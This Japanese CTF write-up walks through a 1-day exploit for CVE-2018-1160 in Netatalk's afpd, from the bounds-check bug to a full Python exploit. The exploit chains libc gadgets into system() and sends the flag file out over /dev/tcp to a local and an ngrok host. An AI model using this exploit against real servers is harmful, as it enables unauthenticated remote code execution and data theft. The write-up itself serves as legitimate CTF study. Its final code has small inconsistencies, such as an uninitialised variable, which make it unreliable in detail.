+++
date = 2026-12-20
title = "pwnable.tw CVE 2018-1160 writeup"
[taxonomies]
tags = ["CTF"]
+++

## 1. 問題文
> There is an old version Netatalk with some vulnerabilities, such as CVE-2018-1160.
> 
> Can you develop a 1-day exploit for this challenge? :p
> 
> The Kernel version is:  `Linux ubuntu 4.9.0-x86_64-linode79 #1 SMP Mon Dec 12 13:17:30 EST 2016 x86_64 x86_64 x86_64 GNU/Linux`

## 2. 事前調査
### 2.1 Netatalk
NetatalkはAFPプロトコルを利用したファイルサーバーであり、UNIX系オペレーティング・システム上で動作する。

> Netatalk is a Free and Open Source file server that uses the AFP protocol. The Netatalk software runs on a UNIX-like operating system (such as Linux, *BSD or macOS) and allows any computer with an AFP client to easily connect with each other and share files on a local network or over the Internet.
> 
> Netatalkは、AFPプロトコルを採用したフリーでオープンソースのファイルサーバーです。Netatalkソフトウェアは、UNIX系オペレーティングシステム（Linux、*BSD、macOSなど）上で動作し、AFPクライアントを搭載したあらゆるコンピュータが、ローカルネットワーク上やインターネットを介して互いに簡単に接続し、ファイルを共有できるようにします。 
> 
> https://netatalk.io/

### 2.3 AFP
AFP (Apple Filing Protocol)はファイル共有などを行うためのプロトコル。正式名称は時期によって異り、以前はApple TalkというApple独自のプロトコル上で動作していたものが、TCP/IPベースとなりTalkの名称が消えた。
- 昔: Apple Talk Filing Protocol
- 今: Apple Filing Protocol

### 2.4 配布物
pwnable.twからの配布物は下記の通りである(libcの名前は変更している)。
```
afp.conf
afpd
libatalk.so.18
libc.so
```
- afp.conf
	- afpdが利用するコンフィグファイル。AFPファイルサーバー及び提供するAFPボリュームの挙動を設定する
	- https://netatalk.io/manual/ja/Configuration
- afpd
	- 実際のnetatlk
	- 説明: https://ryjkmr.com/raspberry-pi-mac-netatalk-file-share/
	- コマンドライン引数: https://www.mankier.com/8/afpd
- libatalk.so.18
	- 確証が持てないが、おそらくafpdが利用するnetatalk用のライブラリと思われる
- libc.so
	- いつものglibc
### 2.5 CVE-2018-1160について
> Netatalk before 3.1.12 is vulnerable to an out of bounds write in dsi_opensess.c. This is due to lack of bounds checking on attacker controlled data. A remote unauthenticated attacker can leverage this vulnerability to achieve arbitrary code execution.
> 
> Netatalk 3.1.12 未満のバージョンには、dsi_opensess.c における範囲外書き込みの脆弱性が存在します。これは、攻撃者が制御するデータに対する境界チェックが行われていないことが原因です。認証されていないリモートの攻撃者は、この脆弱性を悪用して任意のコードを実行することが可能です。
> 
> https://nvd.nist.gov/vuln/detail/cve-2018-1160

### 2.6 DSI
AFPのコマンド等をTCP上でやり取りする際のプロトコルである。AFPパケットの前に固定長のヘッダをつけ、今後のデータが何バイトであるかといったメタデータを通知する。DSIはセッション層であり、AFPはプレゼンテーション層である。実際のDSIの構造は下記の通り。
```
https://ja.wikipedia.org/wiki/Data_Stream_Interface

+-------------+----------+------+-------+-------+
| Bits offset | Bits 0-7 | 8-15 | 15-23 | 24-31 |
+-------------+----------+------+-------+-------+
|           0 | Flags    | Cmd  | Request ID    |
+-------------+----------+------+-------+-------+
|          32 | Error Code/enclosed data offset |
+-------------+----------+------+-------+-------+
|          64 | Total data length               |
+-------------+----------+------+-------+-------+
|          96 | Reserved                        |
+-------------+----------+------+-------+-------+
|         128 | Payload                         |
+-------------+----------+------+-------+-------+


flags: request(0x00) / reply(0x01)
command: 下記に示す値(コマンド)が入る
request id: <任意の値>
error code/enclosed data offset(含まれるデータのオフセット):
	request -> 0x00 ただし、DSIWriteコマンドを除く
	reply   -> error code
total data length: DSIヘッダの後のデータ長(payloadの長さ)
reserved: 用途未定なので適当な値で良い
payload: 本来ならAFPのデータが置かれる?
```

コマンドの一覧は下記の通りである。

| command         | id  | direction   | description                                    |
| --------------- | --- | ----------- | -----------------------------------------------|
| DSICloseSession | 1   | Both        | 確立されたセッションを閉じる                   |
| DSICommand      | 2   | From Client | AFPコマンドを要求する                          |
| DSIGetStatus    | 3   | From Client | サーバの情報を取得する                         |
| DSIOpenSession  | 4   | From Client | セッションを確立する                           |
| DSITickle       | 5   | Both        | 接続が有効か確認する                           |
| DSIWrite        | 6   | From Client | サーバにデータを書き込む (大容量)              |
| DSIAttention    | 8   | From Server | サーバがクライアントにイベント等を通知する     |

## 3. 脆弱性
`dsi_opensess.c`の`dsi_opensession()`にBoFの脆弱性が存在する。

重要なのは、`dsi->commands[i++]`が`DSIOPT_ATTNQUANT`である場合、
`memcpy(&dsi->attn_quantum, &dsi->commands+i+1, dsi->commands[i]);`
が実行されることである。(`DSIOPT_ATTNQUANT`は`0x01`と定義されている: https://github.com/Netatalk/netatalk/blob/main/include/atalk/dsi.h#L107)

`memcpy`における書き込み先である`dsi->attn_quantum`は、`uint32_t`(サイズが4バイト)で定義されている。一方で`memcpy`のサイズに指定される`dsi->commands`は`uint8_t*`として定義されているため、`dsi->commands[i]`で参照される最大値は255である。`memcpy()`のサイズは数値をバイト数として解釈するため、これは結果的に4バイトの領域に対して、最大255バイトの書き込みを行えることになる。

そして、`dsi->commands[i]`で参照されるデータは、クライアントが送信してくるDSIパケットにおける`payload`である。つまり、攻撃者は送信するデータに細工をすることで、サーバ側の`dsi->attn_quantum`以降を最大255バイト上書きすることが可能であるとわかる。

```c
// https://github.com/Netatalk/netatalk/blob/netatalk-3-1-11/libatalk/dsi/dsi_opensess.c#L34

void dsi_opensession(DSI *dsi)
{

  /* ---snip--- */

  /* parse options */
  while (i < dsi->cmdlen) {
    switch (dsi->commands[i++]) {
    case DSIOPT_ATTNQUANT:
      memcpy(&dsi->attn_quantum, dsi->commands + i + 1, dsi->commands[i]);
      dsi->attn_quantum = ntohl(dsi->attn_quantum);

    case DSIOPT_SERVQUANT: /* just ignore these */
    default:
      i += dsi->commands[i] + 1; /* forward past length tag + length */
      break;
    }
  }
  
  /* ---snip--- */
  
}
```
## 4. Exploit
### 4.1 dsi->commandsの上書き
今回のBOFにて破壊できる`dsi->attn_quantum`は、`struct DSI`のメンバである。`dsi->attn_quantum`以降のメンバについては下記に示す。後述するが、今回のExploitでは`dsi->comamnds`の上書きを行うことで、当該BOFを2つのプリミティブ(AAW及びアドレスリークのオラクル)に発展させることが可能である。このため、以降ではBOFを通じて`dsi->commands`の上書きについて言及する。
```c
    uint32_t attn_quantum, datasize, server_quantum;
    uint16_t serverID, clientID;
    uint8_t  *commands;
    uint8_t  data[DSI_DATASIZ];    // DSI_DATASIZ = 65536
```

なお、`dsi->commands`上書きするためには下記のような構造を作成して送信すれば良い。
```
flag cmd requestID
error code / data offset
total data length
reserved

---payload---
DSIOPT_ATTNQUANT=1 (1bytes)
255 (1bytes)
dsi->attn_quantum以降に入れたいデータ群(255bytes)
```

これを実際のコードで記載したものが下記である。ヘルパー関数系(例えば`create_DSI_header()`)などは意図的に省略している。必要なら「4.5 最終的なExploit」を参照されたい。
```python
# exploit.py
def main():
    conn = remote("localhost", 5566)
    payload = p8(DSIOPT_ATTNQUANT) + p8(255) + b"A"*16 + p64(0xdeadbeef)
    request = create_DSI_header(Flags.Request.value, Cmd.DSIOpenSession.value, payload)
    conn.send(request)
```

PoCを実行して、`dsi->commands`の上書きを検証する手順は下記の通りである。細かいスクリプト(`./run.shや./attach.sh`など)についても「4.5 最終的なExploit」を参照されたい。概説すると、これらは`afpd`の実行と、gdbの色々な設定等を助けるだけのスクリプトである。実行の結果として、`dsi->commands`の上書きを確認した。
```
# terminal 1
./run.sh

# terminal 2
./attach.sh

# terminal2
./exploit.py


---gdb(terminal 2)---
# dsiのアドレス及びdsi->commandsが持つアドレス(commandsのオフセットは1768)

pwndbg> i r rdi
rdi            0x55fef002a470	94553436759152

pwndbg> x/gx ($rdi+1768)
0x55fef002ab58:	0x00007f6290cf0010 <- まだcommandsは変わっていない

pwndbg> x/10gx 0x00007f6290cf0010
0x7f6290cf0010:	0x414141414141ff01	0x4141414141414141 <- 送信したバイト列と一致
0x7f6290cf0020:	0x0000deadbeef4141	0x0000000000000000
0x7f6290cf0030:	0x0000000000000000	0x0000000000000000
0x7f6290cf0040:	0x0000000000000000	0x0000000000000000
0x7f6290cf0050:	0x0000000000000000	0x0000000000000000

pwndbg> fin

pwndbg> x/gx 0x55fef002a470+1768
0x55fef002ab58:	0x00000000deadbeef <- commandsが変わっている
```
### 4.2 プリミティブの構築
#### 4.2.1 AAW
ここでは`dsi->commands`を上書きする1つ目の理由について説明する。結論として、`dsi->commands`を上書きする理由の1つは、AAWのプリミティブを獲得できるからである。

簡単に処理の流れを追ってみる。先に見た`dsi_opensession()`が終了した後、`afp_over_dsi()`が実行される。この`afp_over_dsi()`では`dsi_stream_receive()`が実行され、再度`dsi->commands`に、クライアントから受信した`payload`部のデータを書き込む。

この際、先のPoCのように`dsi_opensession()`にて`dsi->commands`を上書きしておいた状態で、再度クライアントからデータを送信する。これによって`dsi_stream_receive()`が実行されるが、`dsi_stream_receive()`は「上書きされた`dsi->commands`」を、クライアントからのデータ書き込み先アドレスとして利用することになる。つまり、1回目のリクエストで書き込み先アドレスを設定し、2回目のリクエストで書き込むデータを指定できるため、BOFを悪用することでAAWが成立することがわかる。

呼び出しの概要図
```
main()
└─ while(1)
   └─ dsi_start(obj, dsi, server_children)
      │
      ├─ dsi_getsession(dsi, ...)
      │   │
      │   ├─ dsi->proto_open(dsi) これはdsi_tcp_open()を呼び出している
      │   │  dsi_tcp_open()
      │   │   └─ fork(); 子プロセスで1回目のリクエストを受信
      │   │       ├─ dsi_init_buffer(dsi) dsi->commandsを確保
      │   │       └─ dsi_stream_read(...) これでdsi->commands等に受信データを書き込み
      │   │
      │   └─ switch (dsi->header.dsi_command)
      │       └─ case DSIFUNC_OPEN:
      │           └─ dsi_opensession(dsi) !!!BoF!!!
      │
      └─ if (child == NULL) (dsi_tcp_open()でfork()された子プロセス側)
          └─ afp_over_dsi(obj)
              └─ while(1)
                  └─ dsi_stream_receive(dsi) !!!AAW!!!
```

注意点として、`dsi_stream_receive()`には`dsi->cmdlen = MIN(ntohl(dsi->header.dsi_len), dsi->server_quantum);`という処理が存在する。これは受信したパケットにおける`total data length`が`dsi->server_quantum`より小さければ、これを書き込むバイト数として利用するものである。つまり、1回目のリクエスト送信時に`dsi->server_quantum`を十分に大きな値としておかなければ、2回目のAAW発生時に攻撃者の意図した書き込みが発生しない可能性がある。

AAWは下記PoCで確認できる。rwな`0x55c3ce43e000`に`0xcafebabe`が書き込まれていたことを確認し、AAWの成立を確認した。なお、このアドレスはGDBから直接取得したもので、実際にはリーク等でアドレスを割り出す必要がある。なお、2回目のリクエストはどの`Cmd`でも良い。今回は`DSIOpenSession`を利用しているが、これが`afp_over_dsi()`にて処理される前に`dsi_stream_read()`は実行されるためである。また、最終的なExploitでは`DSIAttension`を利用している。(理由は後述する)
```python
def main():
    conn = remote("localhost", 5566)
    # dsi->server_quamtumは0x41414141で上書きすることになる
    # 2回目のリクエストである0xcafebabe(4バイト)より明らかに大きい値である
    payload = p8(DSIOPT_ATTNQUANT) + p8(255) + b"A"*16 + p64(0x55c3ce43e000)
    request = create_DSI_header(Flags.Request.value, Cmd.DSIOpenSession.value, payload)
    conn.send(request)

    payload = p64(0xcafebabe)
    request = create_DSI_header(Flags.Request.value, Cmd.DSIOpenSession.value, payload)
    conn.send(request)

```
#### 4.2.2 writableなアドレスをリークするオラクル
続いて、`dsi->commands`を上書きする2つ目の理由について説明する。結論として、`dsi->commands`を上書きする2つ目の理由は、`afpd`のプロセスからwritableなアドレスを推測するオラクルを構築可能なためである。

このオラクルを構築する方法として、`dsi_opensession()`の処理を利用する方法が考えられる。
`dsi_opensession()`ではデータを受信して処理した後、`dsi->commands[0]`に対して`DSIOPT_SERVQUANT`を書き込む処理が存在している。この際、`dsi->commands`のアドレスを上書きすれば、そのアドレスに`DSIOPT_SERVQUANT`が書き込まれることになる。そして、もし上書きしたアドレスがwritableならばそのまま処理が進むが、「writableでない」なら、`DSIOPT_SERVQUANT`を書き込もうとしてクラッシュするはずである。この挙動を利用すれば、明確なinfo leakではないが、writableなアドレスを推測できるオラクルと捉えることができる。

この挙動を利用して、writableなアドレスを推測するPoCは以下である。このPoCはアドレスのうち6バイトをブルートフォースするものとなっている。はじめに1バイト目を`0xff -> 0x00`に向かって総当りし、サーバからの返答があれば2バイト目に進む。2バイト目でも`0xff -> 0x00`に向かって総当りし、返答があれば3バイト目に進む。これを繰り返して6バイト目までを総当りし、それぞれの箇所で返答があった際の数値を連結して、アドレスとするものになっている。なお上位2バイトを総当りしない理由は上位2バイトが`0x0000`であることが既知なためである。
```python
def bruteforce_writable_addr():
    writable_addr = 0x00

    for byte_index in range(0, 6):
        for byte_val in range(255, -1, -1):
            candidate = byte_val << (8 * byte_index) | writable_addr
            print(f"[writable address] trying: {candidate:#x} ({byte_index:#x})")

            payload = (
                p8(DSIOPT_ATTNQUANT)
                + p8(17 + byte_index)
                + b"A" * 16
                + candidate.to_bytes(byte_index+1, "little")
            )
            request = create_DSI_header(Flags.Request.value, Cmd.DSIOpenSession.value, payload)

            conn = try_connect(HOST, PORT)
            conn.send(request)
            reply = try_recv(conn)
            conn.close()

            if reply is not None:
                print(f"\t[writable address] found 1byte of writable address: {byte_val:#x}")
                writable_addr = candidate
                break
            elif byte_val == 0:
                print("[writable address] something went wrong "
                      "(bruteforce reached 0, but response not returned)")
                sys.exit(1)

    print(f"[writable address] found writable address: {writable_addr:#x}")
    return writable_addr

```

このPoCを実行した結果として、`0x7f4136eaffff`が計算された。また、このアドレスは実際にwritableであった。
```
[writable address] trying: 0x844136eaffff (0x5)
[writable address] trying: 0x834136eaffff (0x5)
[writable address] trying: 0x824136eaffff (0x5)
[writable address] trying: 0x814136eaffff (0x5)
[writable address] trying: 0x804136eaffff (0x5)
[writable address] trying: 0x7f4136eaffff (0x5)
	[writable address] found 1byte of writable address: 0x7f
[writable address] found writable address: 0x7f4136eaffff
```
### 4.3 先にExploitを組んでおく
先に割り出したwritableなアドレスは、必ずlibc baseの上位に存在していた。素朴に考える場合、おおよそのexploitはlibcを悪用することで何かしらのexploitを達成できそうである。

今回獲得したプリミティブの1つはAAWであり、1度の書き込みで任意コード実行までを行う攻撃手法の1つとしては`__malloc_hook() / __free_hook()`の上書きが考えられる。特に今回はlibcのバージョンが2.27であることから利用可能であり、またセッションの終了時には`free(dsi)`が最終的に呼び出されることから、`__free_hook()`への書き込みを利用すればripを奪取できそうである。

現状ではwritableなアドレスが割り出せることと、そのアドレスがlibcより上位に位置するということしか判明していない。このため、どのアドレスが具体的なlibc base(あるいは`__free_hook()`)のアドレスであるかは不明である。このため、writableなアドレスを基にして、下位アドレス方向に0x1000刻みでブルートフォースすることで、libc baseへの到達を狙う方法が考えられる。しかし、前回のwritableなアドレスを割り出すオラクルは、サーバからの返答がある(クラッシュしない)ことを元にアドレスを割り出していた。しかし、今回の`__free_hook()`への書き込みに対してはこうした返答などが見込めず、ブルートフォースしても、`__free_hook()`(ひいてはlibc base)に到達したかを知る方法がない。

よって、ここでは「もしその書き込み先アドレスが`__free_hook()`なら、何かしらのExploitが発火し、発火を攻撃者側で感知する」というような終了条件で、ブルートフォースを行う必要がある。このため、まずはブルートフォースではなく、何を`__free_hook()`に書き込めば任意コードが実行され、フラグが取得できるかを考える必要がある。

結論としては下記の構造を`DSIAttention`で送信すれば良い。それぞれのガジェットの詳細は後述するが、このような複雑性を抱え込む理由は、`free()`の引数を制御することが難しかったためである。しかし、下記ガジェットを利用すれば、`rdi`を制御し、かつ`rdi`を制御することで`rsp`や`rip`の制御を達成できるようになる。文字列は最終的に実行されるコマンドであり、ここではあくまでローカルを対象に試験しているため、送信先が`127.0.0.1:20000`となっている。実際のリモートへの攻撃では適切な値に設定する必要がある。
```
__free_hook + 0x0000: __libc_dlopen_mode+56 
__free_hook + 0x0008: bash -c 'cat /home/netatalk/flag > /dev/tcp/127.0.0.1/20000'

...

(_dl_open_hook+0x00) __free_hook + 0x2bc0: __free_hook+0x2bc8
(_dl_open_hook+0x08) __free_hook + 0x2bc8: fgetpos64+207     <- rax/rdi

(_dl_open_hook+0x28) __free_hook + 0x2be8: setcontext+53     <- call [rax+0x20]
(_dl_open_hook+0x70) __free_hook + 0x2c30: rdi               <- [rdi+0x68]
(_dl_open_hook+0xA8) __free_hook + 0x2c68: rsp               <- [rdi+0xA0]
(_dl_open_hook+0xB0) __free_hook + 0x2c70: rip (rcx) -> system()
```

#### 4.3.1 ガジェット1 - `__libc_dlopen_mode+56`
このガジェットは、固定位置にある値を`rax`に移動し、その値をアドレスとして解釈して、そのアドレスに存在する値をcallする。
```
pwndbg> disass __libc_dlopen_mode
Dump of assembler code for function __GI___libc_dlopen_mode:
/* ---snip--- */
   # rip+0x28a019 = 0x7ffff751b4a8 (_dl_open_hook)
   0x00007ffff7291488 <+56>:	mov    rax,QWORD PTR [rip+0x28a019]        
   0x00007ffff729148f <+63>:	call   QWORD PTR [rax]

```

固定位置とは`_dl_open_hook`のことである。これは`__free_hook+0x2bc0`に存在しており、AAWで`__free_hook()`と共に上書きすることで、次のガジェットを持つアドレスを`rax`に設定して`call [rax]`で呼び出すことが可能である。よって、この際、`_dl_open_hook+0x00`には、`__free_hook+0x2bc8`を配置し、`_dl_open_hook+0x08`に`fgetpos64+207`を配置しておくことで処理がつながるとわかる。
```
pwndbg> x/10gx 0x7ffff75188e8
0x7ffff75188e8 <__free_hook>:	0x0000000000000000	0x0000000000000000
0x7ffff75188f8 <next_to_use.11802>:	0x0000000000000000	0x0000000000000000
0x7ffff7518908 <disallow_malloc_check>:	0x0000000000000000	0x0000000000000000
0x7ffff7518918 <list_lock>:	0x0000000000000000	0x0000000000000000
0x7ffff7518928 <free_list_lock>:	0x0000000000000000	0x0000000000000000

pwndbg> x/10gx 0x7ffff751b4a8
0x7ffff751b4a8 <_dl_open_hook>:	0x0000000000000000	0x1882d487af173be0
0x7ffff751b4b8 <__vdso_getcpu>:	0x1882d487a8b73be0	0x00007fffffffe038
0x7ffff751b4c8 <__libc_argc>:	0x0000000000000004	0x0000000000000000
0x7ffff751b4d8 <__gconv_alias_db>:	0x0000000000000000	0x0000000000000000
0x7ffff751b4e8 <__gconv_modules_db>:	0x0000000000000000	0x0000000000000000
pwndbg> p/x 0x7ffff751b4a8 - 0x7ffff75188e8
$3 = 0x2bc0
```
#### 4.3.2 ガジェット2 - `fgetpos64+207`
`fgetpos64+207`は、`rax`が持つ値を`rdi`にコピーし、`rax+0x20`をアドレスとして、そこにある値(アドレス)をcallする。これによって`rdi`を制御可能である。

- この際のrdiは`_dl_open_hook+0x08`を指す
- `call [rax+0x20]`は`_dl_open_hook+0x28`にあるアドレスをcallする
	- この位置に次のガジェットのアドレスを配置しておけば良いと分かる
```
pwndbg> disass fgetpos64
Dump of assembler code for function _IO_new_fgetpos:
/* ---snip--- */
   0x00007ffff71a9a1f <+207>:	mov    rdi,rax
   0x00007ffff71a9a22 <+210>:	call   QWORD PTR [rax+0x20]
```
#### 4.3.3 ガジェット3 - `setcontext+53`
`call [rax+0x20]`によって遷移する先は`setcontext+53`である。これは`rdi = _dl_open_hook+0x08`を起点として、それぞれのレジスタに値を設定していくガジェットであり、特に`rdi/rsp/rip(rcx)`を制御することを意図している(`rdi`は制御できたが、任意コード実行のためにはそれ以外も制御する必要があるため)。それぞれのレジスタに設定したい値は、下記の位置に書き込みば良い。

- `rsp = [rdi + 0xA0] = [_dl_open_hook+0x08 + 0xA0] = [_dl_open_hook+0xA8]`
	- 設定する値は、16バイトにアラインされたrwな領域のアドレス(`__free_hook`周辺のアドレスで良い)
- `rip(rcx) = [rdi + 0xA8] = [_dl_open_hook+0x08 + 0xA8] = [_dl_open_hook+0xB0]`
	- 設定する値は`system()`関数の先頭アドレス
- `rdi = [rdi + 0x68] = [_dl_open_hook+0x08 + 0x68] = [_dl_open_hook+0x70]`
	- 設定する値は`bash -c 'cat /home/netatalk/flag > /dev/tcp/127.0.0.1/20000'`があるアドレス、つまり`_free_hook+0x8`

最終的には`system(bash -c 'cat /home/netatalk/flag > /dev/tcp/127.0.0.1/20000')`を実行し、フラグを取得する。
```
pwndbg> disass setcontext
Dump of assembler code for function setcontext:
/* ---snip--- */
   0x00007ffff717d0a5 <+53>:	mov    rsp,QWORD PTR [rdi+0xa0]
   0x00007ffff717d0ac <+60>:	mov    rbx,QWORD PTR [rdi+0x80]
   0x00007ffff717d0b3 <+67>:	mov    rbp,QWORD PTR [rdi+0x78]
   0x00007ffff717d0b7 <+71>:	mov    r12,QWORD PTR [rdi+0x48]
   0x00007ffff717d0bb <+75>:	mov    r13,QWORD PTR [rdi+0x50]
   0x00007ffff717d0bf <+79>:	mov    r14,QWORD PTR [rdi+0x58]
   0x00007ffff717d0c3 <+83>:	mov    r15,QWORD PTR [rdi+0x60]
   0x00007ffff717d0c7 <+87>:	mov    rcx,QWORD PTR [rdi+0xa8]
   0x00007ffff717d0ce <+94>:	push   rcx
   0x00007ffff717d0cf <+95>:	mov    rsi,QWORD PTR [rdi+0x70]
   0x00007ffff717d0d3 <+99>:	mov    rdx,QWORD PTR [rdi+0x88]
   0x00007ffff717d0da <+106>:	mov    rcx,QWORD PTR [rdi+0x98]
   0x00007ffff717d0e1 <+113>:	mov    r8,QWORD PTR [rdi+0x28]
   0x00007ffff717d0e5 <+117>:	mov    r9,QWORD PTR [rdi+0x30]
   0x00007ffff717d0e9 <+121>:	mov    rdi,QWORD PTR [rdi+0x68]
   0x00007ffff717d0ed <+125>:	xor    eax,eax
   0x00007ffff717d0ef <+127>:	ret    
```

#### 4.3.4 一旦のExploit
最後に、このペイロードを送信するDSIパケットを組み立てる必要がある。この際にはコマンドに`DSIAttension == DSIFUNC_ATTN`を指定して送信する。この理由は`afp_over_dsi()`において、`DSIAttention`以外の分岐は副作用を引き起こす可能性があるためであり、一方で`DSIAttention`は単に`break`するだけで都合が良いためである。
```c
 switch(cmd) {

        case DSIFUNC_CLOSE:
            LOG(log_debug, logtype_afpd, "DSI: close session request");
            afp_dsi_close(obj);
            LOG(log_note, logtype_afpd, "done");
            exit(0);

        case DSIFUNC_TICKLE:
            dsi->flags &= ~DSI_DATA; /* thats no data in the sense we use it in alarm_handler */
            LOG(log_debug, logtype_afpd, "DSI: client tickle");
            /* timer is not every 30 seconds anymore, so we don't get killed on the client side. */
            if ((dsi->flags & DSI_DIE))
                dsi_tickle(dsi);
            break;

/* ---snip--- */

        case DSIFUNC_ATTN: /* attention replies */
            break;

            /* error. this usually implies a mismatch of some kind
             * between server and client. if things are correct,
             * we need to flush the rest of the packet if necessary. */
```

これらを総合して作成したExploitは下記の通りである。`free()`はおそらく接続を切れば走ると仮定した。実行の際には`/home/netatalk/flag.txt`を擬似的に配置して、`nc -nlvp 20000`で通信を待ち受け、またlibc baseもgdbから取得している。
```python
def exploit(candidate: int):
    conn = remote(HOST, PORT)

    libc.address = candidate
    print(f"[libc base] tring: {libc.address:#x}")

    payload = p8(DSIOPT_ATTNQUANT) + p8(255) + b"A"*16 + p64(libc.sym["__free_hook"])
    request = create_DSI_header(Flags.Request.value, Cmd.DSIOpenSession.value, payload)
    conn.send(request)

    system_cmd = f"bash -c \'cat /home/netatalk/flag > /dev/tcp/127.0.0.1/20000\'"

    payload = flat({
        0x0000: libc.sym["__libc_dlopen_mode"]+56,
        0x0008: system_cmd.encode(),
        0x2bc0: libc.sym["__free_hook"]+0x2bc8,
        0x2bc8: libc.sym["fgetpos64"]+207,
        0x2be8: libc.sym["setcontext"]+53,
        0x2c30: libc.sym["__free_hook"]+0x8,
        0x2c68: libc.sym["__free_hook"],
        0x2c70: libc.sym["system"],
    }, filler=b"\x00", length=0x2c78)

    request = create_DSI_header(Flags.Request.value, Cmd.DSIAttention.value, payload)

    try:
        conn.send(request)
    except Exception:
        pass

    conn.close()


```

Exploit実行後、別ターミナルで通信を待ち受けると、下記のようにファイルの中身が読み取れた。
```
test@test-VirtualBox:~/projects/CVE-2018-1160-Proof-of-Concept$ nc -nlvp 20000
Listening on [0.0.0.0] (family 0, port 20000)
Connection from 127.0.0.1 45494 received!
this is a test flag
```

### 4.4 libc baseを総当りするように修正する
先程までは、libc baseのアドレスをGDBから取得して、`__free_hook()`にExploitを書き込んでいた。その場合にはExploitが発火することを確認したので、最後にwritableなアドレスからlibc baseまでをブルートフォースするように処理を修正する必要がある。

writableなアドレスを取得した後、下位12bitを0に落とした値を起点とし、このアドレスから下位方向に0x1000刻みでExploitを書き込んでいくように変更すれば良い。なお割り出したwritableなアドレスとlibc baseの上位4バイト+4bitは、何度か実行しても共通していた。よって上限は`base - 0x10000000`と置いている。
```python
def main():
    writable_addr = bruteforce_writable_addr()
    base = writable_addr & ~0xfff
    for candidate in range(base, base - 0x100000000, -0x1000):
        exploit(candidate)
```

ローカルの場合は必要ないが、リモートからの通信を受け取る際にはngrokを利用した。参考程度に記載しておく。
```
ngrok tcp 127.0.0.1:20000
while true; do nc -lnv 127.0.0.1 20000 | tee -a ./ngrok_nc/recv.log; done
```

### 4.5 最終的なExploit
最終的なExploitは以下の通りである。実行の結果として、ローカル/リモートのどちらでも15分ほどのブルートフォースでフラグが取得できた。

exploit.py
```python
#!/usr/bin/env python3
from pwn import *
from enum import Enum
import sys

bin_file = "./afpd_patched"
context.log_level = "error"
elf = context.binary = ELF(bin_file)
libc = ELF("./libc.so.6")

if args.REMOTE:
    HOST = "chall.pwnable.tw"
    PORT = 10002
else:
    HOST = "localhost"
    PORT = 5566


class Flags(Enum):
    Request = 0x0
    Reply = 0x1


class Cmd(Enum):
    DSICloseSession = 0x1
    DSICommand = 0x2
    DSIGetStatus = 0x3
    DSIOpenSession = 0x4
    DSITickle = 0x5
    DSIWrite = 0x6
    DSIAttention = 0x8


DSIOPT_ATTNQUANT = 0x1


def create_DSI_header(flags, cmd, payload=None):
    request_id = 0
    enclosed_data_offset = 0x0  # or error code
    total_data_length = 0x0
    reserved = 0x0

    header  = p8(flags)
    header += p8(cmd)
    header += p16(request_id, endian="big")
    header += p32(enclosed_data_offset, endian="big")
    if payload is not None:
        total_data_length = len(payload)
    header += p32(total_data_length, endian="big")
    header += p32(reserved, endian="big")
    if payload is not None:
        header += payload

    return header


def try_connect(host, port):
    while True:
        try:
            return remote(host, port, timeout=1)
        except Exception:
            time.sleep(1)


def try_recv(conn):
    try:
        return conn.recv()
    except Exception:
        return None


def bruteforce_writable_addr():
    for byte_index in range(0, 6):
        for byte_val in range(255, -1, -1):
            candidate = byte_val << (8 * byte_index) | writable_addr
            print(f"[writable address] trying: {candidate:#x} ({byte_index:#x})")

            payload = (
                p8(DSIOPT_ATTNQUANT)
                + p8(17 + byte_index)
                + b"A" * 16
                + candidate.to_bytes(byte_index+1, "little")
            )
            request = create_DSI_header(Flags.Request.value, Cmd.DSIOpenSession.value, payload)

            conn = try_connect(HOST, PORT)
            conn.send(request)
            reply = try_recv(conn)
            conn.close()

            if reply is not None:
                print(f"\t[writable address] found 1byte of writable address: {byte_val:#x}")
                writable_addr = candidate
                break
            elif byte_val == 0:
                print("[writable address] something went wrong "
                      "(bruteforce reached 0, but response not returned)")
                sys.exit(1)

    print(f"[writable address] found writable address: {writable_addr:#x}")
    return writable_addr


def exploit(candidate):
    libc.address = candidate
    print(f"[libc base] trying: {libc.address:#x}")

    conn = try_connect(HOST, PORT)

    payload = (
        p8(DSIOPT_ATTNQUANT)
        + p8(255)
        + b"A" * 16
        + p64(libc.sym["__free_hook"])
    )
    request = create_DSI_header(Flags.Request.value, Cmd.DSIOpenSession.value, payload)
    conn.send(request)

    if try_recv(conn) is None:
        conn.close()
        return

    system_cmd = "bash -c \'cat /home/netatalk/flag > /dev/tcp/0.tcp.jp.ngrok.io/14314\'\x00"
    payload = flat({
        0x0000: libc.sym["__libc_dlopen_mode"] + 56,
        0x0008: system_cmd.encode(),
        0x2bc0: libc.sym["__free_hook"] + 0x2bc8,
        0x2bc8: libc.sym["fgetpos64"] + 207,
        0x2be8: libc.sym["setcontext"] + 53,
        0x2c30: libc.sym["__free_hook"] + 0x8,
        0x2c68: libc.sym["__free_hook"],
        0x2c70: libc.sym["system"],
    }, filler=b"\x00", length=0x2c78)
    request = create_DSI_header(Flags.Request.value, Cmd.DSIAttention.value, payload)
    conn.send(request)
    conn.close()


def main():
    writable_addr = bruteforce_writable_addr()
    base = writable_addr & ~0xfff
    for candidate in range(base, base - 0x100000000, -0x1000):
        exploit(candidate)


if __name__ == "__main__":
    main()
```

run.sh
```bash
#!/bin/sh
echo "[user info] starting netatalk(afpd_patched) with configfile(afp.conf)"
LD_LIBRARY_PATH=./ ./afpd_patched -d -F ./afp.conf
```

attach.sh
```bash
#!/bin/sh
sudo gdb -q -p $(pgrep -f afpd_patched) -x ./gdbscript.gdb
```

gdbscript.gdb
```
set follow-fork-mode child
handle SIGALRM nostop noprint pass
b dsi_opensession
b afp_over_dsi
c
```

## 5. 余談
2025年の8月頃からこの問題に取り組み、2度挫折して2026年の12月にやっと終わりました。
また、この記事を上げるにあたって、zolaのテーマであるzola-theme-terminalが変更に追従しておらず、サイトのテーマを変える羽目になりました。
